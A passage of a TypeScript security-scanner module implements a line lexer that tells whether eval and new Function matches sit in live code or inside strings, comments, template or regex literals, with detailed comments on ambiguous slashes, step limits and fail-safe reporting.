 * one character, and the only extra charge (a word, a block comment, a
 * regex literal) is the count of characters that token consumes.
 * Undecidable slashes fork the walk, bounded by 2^MAX_UNDECIDABLE_SLASHES
 * paths per line, so each character is read by at most that many paths:
 * the walk is linear in the line. Its step limit (`walkStepLimit`) grows
 * with the line and sits above that per-path bound at every length, so it
 * guards against a future edit that stops advancing and is never a length
 * cutoff. If it is ever reached, the rest of the path answers "not
 * known", never "inside".
 */
const MAX_WALK_ITERATIONS = 100000;

/** The most steps one lexing path takes per character of its line. */
const WALK_STEPS_PER_CHAR = 2;

/**
 * The step limit of one lexing path on `line`. A path that advances takes
 * at most WALK_STEPS_PER_CHAR steps per character, which is below this
 * limit at every length. The fixed MAX_WALK_ITERATIONS part keeps every
 * line that stayed under the earlier fixed limit walking exactly as it
 * did.
 */
function walkStepLimit(line: string): number {
  return MAX_WALK_ITERATIONS + WALK_STEPS_PER_CHAR * line.length;
}

/** Mask values the string-literal walk writes per position. */
const MASK_CODE = 0;
const MASK_INSIDE = 1;
const MASK_UNKNOWN = 2;

/** Where a position on a line sits, as the string-literal walk reads it. */
export type StringLiteralVerdict = 'inside' | 'code' | 'unknown';

/**
 * HMA-31.AC2: how many undecidable slashes on ONE lexing path may fork the
 * walk before it stops branching and fails toward corroboration.
 */
const MAX_UNDECIDABLE_SLASHES = 6;

/** Keywords after which a `/` opens a regex literal. */
const REGEX_OPENING_KEYWORDS = new Set([
  'return', 'typeof', 'instanceof', 'in', 'of', 'new', 'delete', 'void',
  'throw', 'case', 'else', 'do', 'yield', 'await',
]);

/** A `/` after `)` opens a regex only when the `(` belongs to one of these. */
const PAREN_KEYWORDS_BEFORE_REGEX = new Set(['if', 'while', 'for', 'with']);

/**
 * The ruled opener set (HMA-31.AC2): punctuators after which a `/` opens a
 * regex literal. `(` is listed for fidelity to the ruling although its own
 * branch handles it (it also records itself for the `)` rule). A punctuator
 * NOT in this set is undecidable rather than an opener (HMA-31.AC8): an
 * earlier generalisation "any other operator punctuator opens a regex" read
 * `i++ / 2` as a regex and suppressed the sink after it.
 */
const REGEX_OPENING_PUNCTUATORS = new Set([
  '(', ',', '=', ':', '[', '!', '&', '|', '?', ';', '{',
]);

/** What the next `/` in the walk would be. */
type SlashMeaning = 'regex' | 'division' | 'undecidable';

/**
 * Every identifier character is a word character (HMA-31.AC8). An earlier
 * ASCII-only class dropped `π`, `groß` and friends into the punctuator
 * branch, where the old fallback opened a phantom regex. A lone surrogate
 * half does not match, so an astral identifier falls to the undecidable
 * branch — both-ways lexing, not a phantom opener.
 */
const WORD_CHAR = /[\p{ID_Continue}$]/u;

/**
 * The predicate answers for every sink mention on a line, so the walk runs
 * once per LINE and each call is a mask lookup (HMA-31.AC10). The earlier
 * shape — one forked walk per mention — let a crafted line (six fork points, then
 * hundreds of string mentions) multiply 2^6 lexings by the mention count.
 * A single-entry cache is enough: callers ask about one line's matches
 * before moving to the next.
 */
let insideMaskLine: string | null = null;
let insideMaskCache: Uint8Array | null = null;

/**
 * The last line a blanker (`blankCommentRegions`, `blankTemplateLiteralSpans`)
 * could not settle: it reached its step limit, so a partly blanked copy
 * could hold a phantom quote or backtick where the walk stopped. The blanker
 * returns such a line unblanked and the predicate answers "not known" for
 * every position of it. Same single-entry shape as the mask cache: a caller
 * asks about the line a blanker just returned before it blanks the next
 * one, and every blanker call resets it first.
 */
let unsettledBlankedLine: string | null = null;

/** What the template walk writes per position (see `templateMaskInto`). */
const BLANK_HEAD = 1;
const BLANK_TAIL = 3;

/**
 * The last line `blankTemplateLiteralSpans` walked past the earlier fixed
 * step count (MAX_WALK_ITERATIONS) with template text after that point.
 *
 * The blanker returns such a line exactly as it did when its walk stopped at
 * that count: template text is blanked up to the count and left standing
 * after it, so every match a caller found on the line before, it finds now.
 * The walk itself no longer stops there, and what it settled past the count
 * is kept here for the predicate: `full` is the line with all of its
 * template text blanked, and `blank` holds BLANK_TAIL at each template
 * character past the count. `stringLiteralVerdict` reads `full`, so the
 * closing backtick of a long template opens nothing and the code after it
 * is read as code.
 *
 * `earlierMask` is the reading the line had under the fixed count. It only
 * ever adds a report: a position it read as code stays code. Same
 * single-entry shape as the mask cache, reset by every blanker call.
 */
let tailBlankedLine: {
  line: string;
  full: string;
  blank: Uint8Array;
  earlierMask: Uint8Array | null;
  fullMask: Uint8Array | null;
} | null = null;

/**
 * Where `matchIndex` on `line` sits: 'inside' a string literal, template
 * literal, comment or regex literal; 'code'; or 'unknown' when the walk
 * reached its step limit before it settled the position.
 * `isMatchInsideStringLiteral` answers true only for 'inside'.
 *
 * `stepLimit` is the walk's step limit and defaults to `walkStepLimit(line)`,
 * which a walk never reaches. Tests pass a small one to exercise the limit
 * exits; an answer under an explicit limit is not cached.
 */
export function stringLiteralVerdict(
  line: string,
  matchIndex: number,
  stepLimit?: number,
): StringLiteralVerdict {
  if (matchIndex < 0 || matchIndex >= line.length) return 'code';
  if (line === unsettledBlankedLine) return 'unknown';
  if (stepLimit === undefined && tailBlankedLine !== null && line === tailBlankedLine.line) {
    const note = tailBlankedLine;
    if (note.earlierMask === null || note.fullMask === null) {
      note.earlierMask = new Uint8Array(line.length);
      lexMaskInto(line, 0, 'regex', false, [], 0, 0, note.earlierMask, MAX_WALK_ITERATIONS, MASK_INSIDE);
      note.fullMask = new Uint8Array(line.length);
      lexMaskInto(note.full, 0, 'regex', false, [], 0, 0, note.fullMask, walkStepLimit(note.full));
    }
    // What the reading under the fixed count reported is still reported.
    if (note.earlierMask[matchIndex] !== MASK_INSIDE) return 'code';
    // Template text the walk settled past the count.
    if (note.blank[matchIndex] === BLANK_TAIL) return 'inside';
    const t = note.fullMask[matchIndex];
    return t === MASK_INSIDE ? 'inside' : t === MASK_UNKNOWN ? 'unknown' : 'code';
  }
  let mask: Uint8Array;
  if (stepLimit !== undefined) {
    mask = new Uint8Array(line.length);
    lexMaskInto(line, 0, 'regex', false, [], 0, 0, mask, stepLimit);
  } else {
    if (line !== insideMaskLine) {
      const fresh = new Uint8Array(line.length);
      lexMaskInto(line, 0, 'regex', false, [], 0, 0, fresh, walkStepLimit(line));
      insideMaskLine = line;
      insideMaskCache = fresh;
    }
    mask = insideMaskCache!;
  }
  const v = mask[matchIndex];
  return v === MASK_INSIDE ? 'inside' : v === MASK_UNKNOWN ? 'unknown' : 'code';
}

export function isMatchInsideStringLiteral(line: string, matchIndex: number): boolean {
  return stringLiteralVerdict(line, matchIndex) === 'inside';
}

/**
 * NEMO-009 call-site patterns for TS/JS. Each carries the `g` flag so
 * `hasMatchOutsideLiteral` can walk every match on a line.
 */
const NEMO009_BARE_EVAL = /(?<!\.)\beval\s*\(/g;
const NEMO009_INDIRECT_EVAL_GLOBAL = /\b(?:globalThis|window|self|frames|top|parent)\s*\.\s*eval\s*\(/g;
const NEMO009_INDIRECT_EVAL_COMMA = /\(\s*0\s*,\s*eval\s*\)\s*\(/g;
const NEMO009_NEW_FUNCTION = /new\s+Function\s*\(/g;
const NEMO009_JSON5_PARSE = /JSON5\.parse/g;

/**
 * True when at least one match of `pattern` on `line` starts in real code,
 * as `isMatchInsideStringLiteral` reads the line. Every match is tested, in
 * order, and the search resumes one character after each match's start, so a
 * match that begins inside an earlier one is tested as well. `pattern` must
 * be global; the mask behind the predicate is computed once per line, so
 * each further match costs a lookup.
 */
function hasMatchOutsideLiteral(line: string, pattern: RegExp): boolean {
  if (!pattern.global) {
    throw new Error('hasMatchOutsideLiteral needs a global pattern');
  }
  pattern.lastIndex = 0;
  let match: RegExpExecArray | null;
  while ((match = pattern.exec(line)) !== null) {
    if (!isMatchInsideStringLiteral(line, match.index)) {
      pattern.lastIndex = 0;
      return true;
    }
    pattern.lastIndex = match.index + 1;
  }
  return false;
}

/** End (exclusive) of the word token starting at `i`. */
function scanWordEnd(line: string, i: number): number {
  let j = i + 1;
  while (j < line.length && WORD_CHAR.test(line[j])) j++;
  return j;
}

/**
 * End of the regex literal whose opening `/` sits at `i`: the index just
 * past the closing `/` and its flags, or -1 when the literal does not close
 * on the line. Backslash escapes are honoured and a `[...]` class is
 * skipped as a unit — a `/` inside it does not close the literal.
 */
function scanRegexLiteralEnd(line: string, i: number): number {
  let j = i + 1;
  let closed = false;
  while (j < line.length) {
    const cj = line[j];
    if (cj === '\\') {
      j += 2;
      continue;
    }
    if (cj === '[') {
      j++;
      while (j < line.length) {
        if (line[j] === '\\') {
          j += 2;
          continue;
        }
        if (line[j] === ']') break;
        j++;
      }
      if (j < line.length) j++; // past `]`
      continue;
    }
    if (cj === '/') {
      closed = true;
      j++;
      break;
    }
    j++;
  }
  if (!closed) return -1;
  while (j < line.length && WORD_CHAR.test(line[j])) j++; // flags
  return j;
}

/**
 * Slash meaning after a `)`, given the index of its same-line `(` (undefined
 * when the `(` is not on this line, which is undecidable). Regex iff the `(`
 * is preceded by if, while, for or with — and that word is the KEYWORD, not
 * a keyword-spelled method name: `obj.if(y) / 2` is a division (HMA-31.AC7).
 */
function slashMeaningAfterCloseParen(line: string, openIndex: number | undefined): SlashMeaning {
  if (openIndex === undefined) return 'undecidable';
  let k = openIndex - 1;
  while (k >= 0 && (line[k] === ' ' || line[k] === '\t')) k--;
  let w = k;
  while (w >= 0 && WORD_CHAR.test(line[w])) w--;
  if (w >= 0 && line[w] === '.') return 'division';
  return PAREN_KEYWORDS_BEFORE_REGEX.has(line.slice(w + 1, k + 1)) ? 'regex' : 'division';
}

/**
 * One lexing of `line` from `start` to the end of the line, writing 1 into
 * `mask` at every position that sits inside a string literal, comment, or
 * regex literal. `slashMeaningIn` is what a `/` at `start` would open;
 * `afterDotIn` is whether the previous significant character is `.` (a word
 * after it is a property name, HMA-31.AC7); `parenStack` holds the indices
 * of `(` tokens this lexing has seen (so `)` can find its same-line
 * partner); `undecidableCount` and `itersIn` are this PATH's budgets — a
 * fork inherits the spent amount rather than sharing a pool, so branching
 * alone cannot exhaust the iteration cap. `limit` is the path's step limit
 * (`walkStepLimit(line)` outside tests); past it the rest of the path is
 * written `limitFill`, which is MASK_UNKNOWN for every answer the predicate
 * gives. The one other value, MASK_INSIDE under the fixed
 * MAX_WALK_ITERATIONS, rebuilds the reading a line had before the limit
 * grew with the line; `stringLiteralVerdict` uses that reading only to
 * keep a position it called code as code (see `tailBlankedLine`), never to
 * answer "inside" by itself.
 */
function lexMaskInto(
  line: string,
  start: number,
  slashMeaningIn: SlashMeaning,
  afterDotIn: boolean,
  parenStack: number[],
  undecidableCount: number,
  itersIn: number,
  mask: Uint8Array,
  limit: number,
  limitFill: number = MASK_UNKNOWN,
): void {
  let i = start;
  let slashMeaning: SlashMeaning = slashMeaningIn;
  let afterDot = afterDotIn;
  let iters = itersIn;
  while (i < line.length) {
    if (++iters > limit) {
      // Not reached while every step advances (see walkStepLimit). If an
      // edit ever breaks that, the rest of this path is "not known", which
      // no caller reads as text: the finding is reported.
      mask.fill(limitFill, i);
      return;
    }
    const c = line[i];
    if (c === '/') {
      const next = line[i + 1];
      // `//` is always a line comment and `/*` always opens a block
      // comment — an empty regex is spelled `/(?:)/`. Comments are
      // whitespace to the token stream: they do not change slashMeaning.
      if (next === '/') {
        mask.fill(1, i + 1);
        return;
      }
      if (next === '*') {
        const end = line.indexOf('*/', i + 2);
        if (end === -1) {
          mask.fill(1, i + 1);
          return;
        }
        mask.fill(1, i + 1, end + 2);
        iters += end + 2 - i;
        i = end + 2;
        continue;
      }
      if (slashMeaning === 'undecidable') {
        if (undecidableCount >= MAX_UNDECIDABLE_SLASHES) {
          // Fail toward corroboration: past the budget the rest of the
          // line answers "not inside", so a line the lexer cannot settle
          // never suppresses a sink.
          return;
        }
        // Lex both ways; a position is "inside" only where both lexings
        // say so — disagreement fails toward corroboration — and "not
        // known" where either lexing could not settle it.
        const regexMask = new Uint8Array(line.length);
        const divisionMask = new Uint8Array(line.length);
        lexMaskInto(line, i, 'regex', false, [...parenStack], undecidableCount + 1, iters, regexMask, limit, limitFill);
        lexMaskInto(line, i, 'division', false, [...parenStack], undecidableCount + 1, iters, divisionMask, limit, limitFill);
        for (let k = i; k < line.length; k++) {
          const r = regexMask[k];
          const d = divisionMask[k];
          mask[k] =
            r === MASK_INSIDE && d === MASK_INSIDE
              ? MASK_INSIDE
              : r === MASK_UNKNOWN || d === MASK_UNKNOWN
                ? MASK_UNKNOWN
                : MASK_CODE;
        }
        return;
      }
      if (slashMeaning === 'division') {
        i++;
        slashMeaning = 'regex'; // an operand position follows the operator
        afterDot = false;
        continue;
      }
      // The slash opens a regex literal.
      const end = scanRegexLiteralEnd(line, i);
      if (end === -1) {
        mask.fill(1, i + 1); // unterminated: the rest sits inside the literal
        return;
      }
      mask.fill(1, i + 1, end); // the literal's body, closing `/` and flags
      iters += end - i;
      i = end;
      slashMeaning = 'division'; // a regex literal is a value
      afterDot = false;
      continue;
    }
    if (c === "'" || c === '"') {
      // A backslash escape consumes the next character if one exists; a
      // trailing backslash at end of line consumes only itself.
      let j = i + 1;
      let closed = false;
      while (j < line.length) {
        if (++iters > limit) {
          // The quote at `i` may or may not close: from it on, not known.
          // (The earlier reading left the quote itself as code.)
          mask.fill(limitFill, limitFill === MASK_UNKNOWN ? i : i + 1);
          return;
        }
        const cj = line[j];
        if (cj === '\\' && j + 1 < line.length) {
          j += 2;
          continue;
        }
        if (cj === c) {
          closed = true;
          break;
        }
        j++;
      }
      // The closing quote still counts as inside, as the walker always
      // answered; an unclosed string owns the rest of the line.
      if (!closed) {
        mask.fill(1, i + 1);
        return;
      }
      mask.fill(1, i + 1, j + 1);
      i = j + 1;
      slashMeaning = 'division'; // a string literal is a value
      afterDot = false;
      continue;
    }
    if (c === '`') {
      let j = i + 1;
      let closed = false;
      while (j < line.length) {
        if (++iters > limit) {
          mask.fill(limitFill, j);
          return;
        }
        const cj = line[j];
        if (cj === '\\' && j + 1 < line.length) {
          mask[j] = 1;
          mask[j + 1] = 1;
          j += 2;
          continue;
        }
        if (cj === '$' && line[j + 1] === '{') {
          // Template interpolation is a re-entry into code state. Scan a
          // brace-depth counter to the matching `}`; the span between the
          // braces is real code and stays unmasked.
          mask[j] = 1;
          mask[j + 1] = 1;
          let depth = 1;
          let k = j + 2;
          while (k < line.length && depth > 0) {
            if (++iters > limit) {
              mask.fill(limitFill, k);
              return;
            }
            const ck = line[k];
            if (ck === '{') depth++;
            else if (ck === '}') depth--;
            k++;
          }
          if (depth === 0) {
            mask[k - 1] = 1; // the closing `}` of the interpolation
            j = k;
          } else {
            j = line.length;
          }
          continue;
        }
        mask[j] = 1;
        if (cj === '`') {
          closed = true;
          break;
        }
        j++;
      }
      if (!closed) return; // interior already masked; `${...}` spans stay code
      i = j + 1;
      slashMeaning = 'division'; // a template literal is a value
      afterDot = false;
      continue;
    }
    if (WORD_CHAR.test(c)) {
      const j = scanWordEnd(line, i);
      // After `.` a word is a property name — an identifier, never a
      // keyword — so it cannot open a regex (HMA-31.AC7).
      slashMeaning =
        !afterDot && REGEX_OPENING_KEYWORDS.has(line.slice(i, j)) ? 'regex' : 'division';
      iters += j - i;
      i = j;
      afterDot = false;
      continue;
    }
    if (c === '(') {
      parenStack.push(i);
      slashMeaning = 'regex';
      afterDot = false;
      i++;
      continue;
    }
    if (c === ')') {
      slashMeaning = slashMeaningAfterCloseParen(line, parenStack.pop());
      afterDot = false;
      i++;
      continue;
    }
    if (c === '}') {
      slashMeaning = 'undecidable';
      afterDot = false;
      i++;
      continue;
    }
    if (c === ']') {
      slashMeaning = 'division';
      afterDot = false;
      i++;
      continue;
    }
    if (c === '.') {
      // Member access: the word that follows is a property name. A `/`
      // straight after `.` is not valid JavaScript under either reading;
      // division keeps it in the fail-toward-corroboration direction.
      slashMeaning = 'division';
      afterDot = true;
      i++;
      continue;
    }
    if (c === ' ' || c === '\t' || c === '\r' || c === '\v' || c === '\f') {
      i++;
      continue;
    }
    // The ruled opener set opens a regex. Any OTHER punctuator (`+` `-`
    // `*` `<` `>` `~` `^` `%` …) is undecidable rather than an opener
    // (HMA-31.AC8): `i++ / 2` is a division the earlier fallback mis-read as
    // a regex, while `a + /re/.source` really does open one — both ways are
    // lexed and only agreement suppresses.
    slashMeaning = REGEX_OPENING_PUNCTUATORS.has(c) ? 'regex' : 'undecidable';
    afterDot = false;
    i++;
  }
}

/**
 * Blank the comment regions of ONE line, carrying block-comment state across the
 * line boundary in `state`, and return a line of the same length with every
 * comment character replaced by a space.
 *
 * `isMatchInsideStringLiteral` above already answers this for strings and for a
 * block comment that opens and closes on the line it is asked about, which is
 * all its four NEMO-009 call sites need: they ask about one line at a time and
 * about code they were already walking line by line. A FILE-WIDE reader sees
 * something they do not — the body of a doc comment, where every line after the
 * first carries no opener. `src/hardening/scanner.ts` self-flagged CRITICAL on
 * the `eval(...)` written in the doc comment above that very helper (#475), so
 * the block state has to survive the line boundary. Kept as a separate function
 * rather than folded into the predicate, whose signature is per-line and whose
 * existing callers pass no state.
 *
 * SAME LENGTH IN, SAME LENGTH OUT. A caller can measure an offset on the
 * returned line and hand it straight back to `isMatchInsideStringLiteral`, which
 * is the point: comments are handled here, strings there, and neither function
 * grows a second job.
 *
 * Quote-aware, so `"http://example"` is not read as a line comment and `'/*'` is
 * not read as a comment opener. Quote state does NOT carry across lines: a
 * template literal spanning lines is read as code on its continuation lines.
 * That direction over-reports rather than under-reports, and it is the same
 * limit the per-line predicate already has, stated rather than silently shared.
 * (`blankTemplateLiteralSpans` below repays that limit's template-literal half
 * for the NEMO-009 gate, which threads its own carried state the way the sink
 * walker threads this one.)
 * Regex literals ARE lexed here, under the predicate's own slash-meaning
 * rules (HMA-31.AC9): a literal's body is copied through verbatim, so the
 * `//` in `/^https?:\/\//` does not open a phantom line comment and the `/*`
 * in `/\/*$/` does not open a phantom block comment — an earlier quote-only
 * reading of that second literal blanked every following line up to a `*\/`,
 * which is blanking MORE, not less, and swallowed real sinks. An undecidable
 * slash is lexed both ways: a character is blanked only when both lexings
 * call it a comment, and the block-comment state carries out of the line
 * only when both lexings agree it is open — the same fail-toward-
 * corroboration direction the predicate rules.
 */
export function blankCommentRegions(
  line: string,
  state: { inBlockComment: boolean },
  stepLimit: number = walkStepLimit(line),
): string {
  unsettledBlankedLine = null;
  tailBlankedLine = null;
  const blank = new Uint8Array(line.length);
  const endsInBlock = blankMaskInto(
    line, 0, 'regex', false, [], state.inBlockComment, 0, 0, blank, stepLimit,
  );
  if (endsInBlock === null) {
    // The walk reached its step limit (not reached while it advances, see
    // walkStepLimit): nothing on the line is blanked, the carry is dropped,
    // and the predicate answers "not known" for every position of the
    // line, so a caller reports what it finds there.
    state.inBlockComment = false;
    unsettledBlankedLine = line;
    return line;
  }
  state.inBlockComment = endsInBlock;
  let out = '';
  for (let i = 0; i < line.length; i++) out += blank[i] === 1 ? ' ' : line[i];
  return out;
}

/**
 * One lexing of `line` from `start` for the blanker: writes 1 into `blank`
 * at every comment character (delimiters included) and returns whether the
 * line ends inside a block comment, or null when the walk reached its step
 * limit and the line is not settled. Token walking — words, parens, the
 * opener set, `.`-prefixed property names — mirrors `lexMaskInto` through
 * the shared helpers, because which `/` opens a comment is decided by the
 * same slash meaning that decides which `/` opens a regex.
 */
function blankMaskInto(
  line: string,
  start: number,
  slashMeaningIn: SlashMeaning,
  afterDotIn: boolean,
  parenStack: number[],
  inBlockIn: boolean,
  undecidableCount: number,
  itersIn: number,
  blank: Uint8Array,
  limit: number,
): boolean | null {
  let i = start;
  let slashMeaning: SlashMeaning = slashMeaningIn;
  let afterDot = afterDotIn;
  let inBlock = inBlockIn;
  let iters = itersIn;
  while (i < line.length) {
    if (++iters > limit) {
      // Not reached while every step advances (see walkStepLimit). A
      // partly blanked line could leave a phantom quote where the walk
      // stopped, so the whole line is unsettled: blankCommentRegions
      // blanks none of it and the predicate answers "not known" for it.
      return null;
    }
    if (inBlock) {
      if (line[i] === '*' && line[i + 1] === '/') {
        blank[i] = 1;
        blank[i + 1] = 1;
        inBlock = false;
        i += 2;
        continue; // comments are whitespace: slashMeaning is unchanged
      }
      blank[i] = 1;
      i += 1;
      continue;
    }
    const c = line[i];
    if (c === '/') {
      const next = line[i + 1];
      if (next === '/') {
        blank.fill(1, i);
        return false;
      }
      if (next === '*') {
        blank[i] = 1;
        blank[i + 1] = 1;
        inBlock = true;
        i += 2;
        continue;
      }
      if (slashMeaning === 'undecidable') {
        if (undecidableCount >= MAX_UNDECIDABLE_SLASHES) {
          // Past the budget: blank nothing further and drop the block
          // state — kept text over-reports at worst, and the predicate
          // fails toward corroboration on the same line.
          return false;
        }
        // Lex both ways; blank only what both lexings call a comment, and
        // carry the block state out only when both agree it is open.
        const regexBlank = new Uint8Array(line.length);
        const divisionBlank = new Uint8Array(line.length);
        const regexEndsInBlock = blankMaskInto(
          line, i, 'regex', false, [...parenStack], false, undecidableCount + 1, iters, regexBlank, limit,
        );
        const divisionEndsInBlock = blankMaskInto(
          line, i, 'division', false, [...parenStack], false, undecidableCount + 1, iters, divisionBlank, limit,
        );
        if (regexEndsInBlock === null || divisionEndsInBlock === null) return null;
        for (let k = i; k < line.length; k++) blank[k] = regexBlank[k] & divisionBlank[k];
        return regexEndsInBlock && divisionEndsInBlock;
      }
      if (slashMeaning === 'division') {
        i++;
        slashMeaning = 'regex';
        afterDot = false;
        continue;
      }
      // A regex literal is copied through verbatim (HMA-31.AC9): a `//`
      // or `/*` inside its body is regex text, not a comment opener.
      const end = scanRegexLiteralEnd(line, i);
      if (end === -1) return false; // unterminated: keep the text; the predicate owns it
      iters += end - i;
      i = end;
      slashMeaning = 'division';
      afterDot = false;
      continue;
    }
    if (c === "'" || c === '"' || c === '`') {
      let j = i + 1;
      let closed = false;
      while (j < line.length) {
        if (++iters > limit) return null;
        if (line[j] === '\\' && j + 1 < line.length) {
          j += 2;
          continue;
        }
        if (line[j] === c) {
          closed = true;
          break;
        }
        j++;
      }
      if (!closed) return false; // an unclosed quote owns the rest: nothing there is a comment
      i = j + 1;
      slashMeaning = 'division';
      afterDot = false;
      continue;
    }
    if (WORD_CHAR.test(c)) {
      const j = scanWordEnd(line, i);
      slashMeaning =
        !afterDot && REGEX_OPENING_KEYWORDS.has(line.slice(i, j)) ? 'regex' : 'division';
      iters += j - i;
      i = j;
      afterDot = false;
      continue;
    }
    if (c === '(') {
      parenStack.push(i);
      slashMeaning = 'regex';
      afterDot = false;
      i++;
      continue;
    }
    if (c === ')') {
      slashMeaning = slashMeaningAfterCloseParen(line, parenStack.pop());
      afterDot = false;
      i++;
      continue;
    }
    if (c === '}') {
      slashMeaning = 'undecidable';
      afterDot = false;
      i++;
      continue;
    }
    if (c === ']') {
      slashMeaning = 'division';
      afterDot = false;
      i++;
      continue;
    }
    if (c === '.') {
      slashMeaning = 'division';
      afterDot = true;
      i++;
      continue;
    }
    if (c === ' ' || c === '\t' || c === '\r' || c === '\v' || c === '\f') {
      i++;
      continue;
    }
    slashMeaning = REGEX_OPENING_PUNCTUATORS.has(c) ? 'regex' : 'undecidable';
    afterDot = false;
    i++;
  }
  return inBlock;
}

/**
 * Blank the spans of ONE line that sit inside a MULTI-LINE template literal,
 * carrying the template state across the line boundary in `state`, and return
 * a line of the same length with every such character replaced by a space.
 *
 * `isMatchInsideStringLiteral` above lexes its line from column 0 in code
 * state, so a continuation line of a backtick literal spanning lines is read
 * as code — the limit `blankCommentRegions` states for itself. For NEMO-009
 * that limit meant a token standing alone on a continuation line (a skill
 * document held in a template literal, say) was flagged as a live sink. The
 * NEMO-009 TS/JS gate threads one state object through its line loop and
 * hands each line through here first — the same shape the AST sink walker
 * already threads through `blankCommentRegions`.
 *
 * SAME LENGTH IN, SAME LENGTH OUT: a match index measured on the returned
 * line hands straight back to `isMatchInsideStringLiteral`, which keeps
 * owning the strings, comments and regex literals of the line itself. Only
 * template-literal spans are blanked here — a line that cannot touch the
 * carried state comes back verbatim.
 *
 * `${...}` interpolation is a re-entry into code state and stays unblanked:
 * an eval( inside the interpolation executes and must keep firing. The walk
 * is quote-, comment- and regex-aware through the same slash-meaning rules
 * the predicate uses — inside the interpolation too, so a `}` sitting in a
 * quoted string, comment or regex literal there never closes the
 * interpolation early — and block-comment state is carried across lines for one
 * reason — a stray backtick in a doc comment (a markdown code fence, say)
 * must not open a phantom template that swallows the real code after it.
 * Every end-of-line state the walk cannot settle — an interpolation left
 * open, an unclosed ordinary quote, the fork budget spent — drops the carry
 * and reads the next line as code: over-reporting, never under-reporting,
 * the direction every walker in this file rules.
 *
 * LONG LINES. The walk reads a line of any length to its end. A walk that
 * takes more than MAX_WALK_ITERATIONS steps (the count it used to stop at)
 * keeps two things as they were at that count, because both only add
 * reports: the returned line leaves the template text past the count
 * standing, and neither carry leaves the line, so the lines after it are
 * read as code. What the walk settled past the count goes to the predicate
 * beside the returned line (`tailBlankedLine`): the rest of the template is
 * text, its closing backtick opens nothing, and the code after it is code.
 */
export function blankTemplateLiteralSpans(
  line: string,
  state: { inTemplateLiteral: boolean; inBlockComment: boolean },
  stepLimit: number = walkStepLimit(line),
): string {
  unsettledBlankedLine = null;
  tailBlankedLine = null;
  // A line that starts in code state and holds neither a backtick nor a
  // block-comment opener can neither blank anything nor change the carry,
  // so the walk is skipped rather than run over every line of every file.
  if (
    !state.inTemplateLiteral &&
    !state.inBlockComment &&
    !line.includes('`') &&
    !line.includes('/*')
  ) {
    return line;
  }
  const blank = new Uint8Array(line.length);
  const end = templateMaskInto(
    line, 0, 'regex', false, [], state.inTemplateLiteral, state.inBlockComment, [], 0, 0, blank, stepLimit,
  );
  if (end === null) {
    // The walk reached its step limit (not reached while it advances, see
    // walkStepLimit). Blanking up to that point would leave the closing
    // backtick of a template standing as an opener over the real code
    // after it, so nothing on the line is blanked, both carries are
    // dropped, and the predicate answers "not known" for every position of
    // the line: a caller reports what it finds there.
    state.inTemplateLiteral = false;
    state.inBlockComment = false;
    unsettledBlankedLine = line;
    return line;
  }
  state.inTemplateLiteral = end.inTemplateLiteral;
  state.inBlockComment = end.inBlockComment;
  let out = '';
  let hasTail = false;
  for (let i = 0; i < line.length; i++) {
    out += blank[i] === BLANK_HEAD ? ' ' : line[i];
    if (blank[i] === BLANK_TAIL) hasTail = true;
  }
  if (hasTail) {
    // The walk passed the earlier fixed step count inside template text.
    // The returned line is the one a caller got before; the predicate is
    // handed the fully blanked reading beside it (see tailBlankedLine).
    let full = '';
    for (let i = 0; i < line.length; i++) full += blank[i] === 0 ? line[i] : ' ';
    tailBlankedLine = { line: out, full, blank, earlierMask: null, fullMask: null };
  }
  return out;
}

/**
 * One lexing of `line` from `start` for the template blanker: writes 1 into
 * `blank` at every character of a template-literal span (delimiters and text,
 * never the `${...}` interpolation interior) and returns the two carries the
 * line ends with. Token walking — words, parens, the opener set, `.`-prefixed
 * property names — mirrors `lexMaskInto` through the shared helpers, because
 * whether a backtick is a template opener or regex/string/comment text is
 * decided by the same slash meaning that decides which `/` opens a regex.
 * `${...}` interpolation re-enters this same code walk with a brace depth
 * pushed onto `interpDepths` (one entry per open interpolation, so templates
 * nest): the interior's strings, comments and regex literals are lexed under
 * the same rules, and only a code-level `}` at depth zero hands the walk back
 * to template text — a `}` inside any of them never closes the interpolation.
 * An interpolation still open at end of line is an unsettled state and drops
 * the carry. On an undecidable slash both readings are lexed: a character is
 * blanked, and a carry survives the line, only when both lexings agree.
 * Returns null when the walk reached its step limit: the line is not settled.
 * A template character is written BLANK_HEAD while the path is within
 * MAX_WALK_ITERATIONS steps and BLANK_TAIL after it, and a path that passed
 * that count returns no carry (see `blankTemplateLiteralSpans`, LONG LINES).
 */
function templateMaskInto(
  line: string,
  start: number,
  slashMeaningIn: SlashMeaning,
  afterDotIn: boolean,
  parenStack: number[],
  inTemplateIn: boolean,
  inBlockIn: boolean,
  interpDepths: number[],
  undecidableCount: number,
  itersIn: number,
  blank: Uint8Array,
  limit: number,
): { inTemplateLiteral: boolean; inBlockComment: boolean } | null {
  const DROP_CARRY = { inTemplateLiteral: false, inBlockComment: false };
  let i = start;
  let slashMeaning: SlashMeaning = slashMeaningIn;
  let afterDot = afterDotIn;
  let inTemplate = inTemplateIn;
  let inBlock = inBlockIn;
  let iters = itersIn;
  // What this path writes for a template character: BLANK_HEAD up to the
  // earlier fixed step count, BLANK_TAIL once the path has passed it.
  let written = BLANK_HEAD;
  while (i < line.length) {
    if (++iters > limit) {
      // Not reached while every step advances (see walkStepLimit). What is
      // blanked so far may end inside a template, so the whole line is
      // unsettled: blankTemplateLiteralSpans blanks none of it.
      return null;
    }
    if (iters > MAX_WALK_ITERATIONS) written = BLANK_TAIL;
    if (inBlock) {
      // Comment text is the predicate's business, not this walker's: no
      // blanking, and no backtick in here opens a template.
      if (line[i] === '*' && line[i + 1] === '/') {
        inBlock = false;
        i += 2;
        continue; // comments are whitespace: slashMeaning is unchanged
      }
      i++;
      continue;
    }
    if (inTemplate) {
      const cj = line[i];
      if (cj === '\\' && i + 1 < line.length) {
        blank[i] = written;
        blank[i + 1] = written;
        i += 2;
        continue;
      }
      if (cj === '$' && line[i + 1] === '{') {
        // Template interpolation is a re-entry into code state: push a
        // brace depth and fall back into the code walk below, which owns
        // the interior's strings, comments and regex literals. A `}`
        // inside any of those never closes the interpolation — the bug a
        // bare brace counter had: `${'}'; eval(x)}` closed at the quoted
        // brace and blanked the live eval( after it as template text,
        // under-reporting. The span between the braces is real code and
        // stays unblanked.
        blank[i] = written;
        blank[i + 1] = written;
        interpDepths.push(0);
        inTemplate = false;
        slashMeaning = 'regex';
        afterDot = false;
        i += 2;
        continue;
      }
      blank[i] = written;
      if (cj === '`') {
        inTemplate = false;
        slashMeaning = 'division'; // a template literal is a value
        afterDot = false;
      }
      i++;
      continue;
    }
    const c = line[i];
    if (c === '/') {
      const next = line[i + 1];
      if (next === '/') {
